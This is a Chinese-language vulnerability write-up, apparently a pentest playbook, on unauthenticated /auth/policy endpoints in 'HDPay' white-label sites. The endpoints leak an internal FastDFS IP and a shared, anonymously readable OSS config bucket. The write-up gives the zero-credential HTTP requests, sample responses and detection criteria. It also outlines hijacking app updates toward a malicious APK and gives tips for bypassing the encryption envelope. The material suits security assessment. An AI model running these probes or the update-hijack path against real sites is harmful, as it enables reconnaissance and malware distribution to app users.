# HDPay 系白标站 /auth/policy/* 匿名配置泄露（内部 FastDFS IP + OSS 配置桶）

## 原理
`/auth/policy/getVersion`、`/auth/policy/getAppVersion` 属于 App 版本策略的公开配置面，
后端未挂鉴权过滤器，且返回明文 JSON（不走 `/api` 那套 `encrypt-key` + AES-256-ECB 信封）。
`appVersionUrl` 填的是内部 FastDFS 文件服务器的裸 IP + `group1/M00/...` 路径（本应由 CDN 回源的地址），
等于把绕过 CDN 的源站/内网侧线索直接吐出来；`getAppVersion` 再给出公网 OSS accelerate 配置桶的对象 key，
该对象匿名可读、内容为 App 更新配置（`downloadUrl` / `officialWebsite` / `h5Url` / `package`），
实测同一桶里混着多个品牌的配置 → 配置桶跨品牌共用。

## 请求（零凭据）

### 1) 版本策略
```http
GET /auth/policy/getVersion HTTP/1.1
Host: <目标主机>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: application/json, text/plain, */*
```
```json
HTTP/1.1 200
{"code":200,"data":{
  "officialWebsite":"https://<官网分发域>/download",
  "package":"<App 包名>",
  "versionNumber":"1.0.5",
  "appVersionUrl":"http://<内部IP>/group1/M00/02/A3/<hash>.jpg",
  "Android":"https://<安卓分发域>/...",
  "IOS":"https://<iOS 分发域>/..."
}}
```

要点：
- `appVersionUrl` 命中 `http://<裸IP>/group1/M00/` → FastDFS 形态的内部文件服务器地址。
- `officialWebsite` / `Android` / `IOS` 给出全部分发域名，可用于分发链溯源与取包。

### 2) 配置表行（拿 OSS 桶 + 对象 key）
```http
GET /auth/policy/getAppVersion HTTP/1.1
Host: <目标主机>
User-Agent: <同上>
```
```json
HTTP/1.1 200
{"code":200,
 "data":[{"id":"57","code":"240105-1","name":"https://<bucket>.oss-accelerate.aliyuncs.com/index01.txt"}],
 "message":"获取成功"}
```

### 3) 读配置对象（按已知 key，不列桶）
```http
GET /index01.txt HTTP/1.1
Host: <bucket>.oss-accelerate.aliyuncs.com
```
```http
HTTP/1.1 200
Content-Length: 7169

{"officialWebsite":"...","package":"<另一品牌的包名>","downloadUrl":"https://<另一品牌后台域>/dl/<xxx>_update.apk","h5Url":"..."}
```

## 判据（三档）
1. `/auth/policy/getVersion` → 200 且 JSON 含 `appVersionUrl` 指向裸 IP 的 `/group1/M00/` 路径 ⇒ 内部文件服务器 IP 泄露成立。
2. `/auth/policy/getAppVersion` → 200 且 `data[].name` 是 `*.oss-accelerate.aliyuncs.com/<key>` ⇒ 配置桶坐标取得。
3. 零凭据 GET 该 key → 200 + 可解析 JSON，且内容含 `package`/`downloadUrl` ⇒ 配置对象匿名可读；
   若配置里出现与本目标包名不同的品牌 ⇒ 跨品牌共用配置桶。

## 能力边界（做什么 / 不做什么）
- 读：桶 `?list-type=2` 常见 403 AccessDenied（只有 GetObject 公开策略），但已知/猜到的 key 仍可逐个读。
- 写：桶是否可匿名 PUT 与本接口无关，必须另做无损探测（PUT 探针对象 → 读回 → DELETE），未验证前不要宣称可投毒。
  一旦证实可写，攻击路径是篡改 `index01.txt` / `index*.txt` 里的 `downloadUrl`，把 App 强制更新指向恶意 APK（分发劫持）。
- 内部 IP：仅登记为线索，不在未授权范围内直连扫描；本方网络出口常被白名单拦（403 Proxy-Authenticate / 超时），那不是"服务不存在"。

## 交叉验证（排除旁路伪象）
同一接口经目标自己的加密封装通道（前端 bundle 内 API 公私钥复刻的 `/api` 信封）请求，返回逐字段一致 ⇒
说明不是某个明文旁路的特例，而是后端接口本身零鉴权。

## 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 403 / HTML 挑战页 | 前置 Cloudflare 或本机系统代理 | 带浏览器 UA 与 Accept 头；`curl --noproxy '*'` |
| 400 / 加密封包 | `/auth` 也被套了信封 | 用前端 bundle 的 API RSA 私钥复刻 `encrypt-key` 信封再发 |
| 200 但 `data` 空数组 | 该渠道未配置版本 | 换站点或换 `code`/渠道再试 |
| 内部 IP 403/超时 | 出口不在白名单 | 只留线索，不扫段 |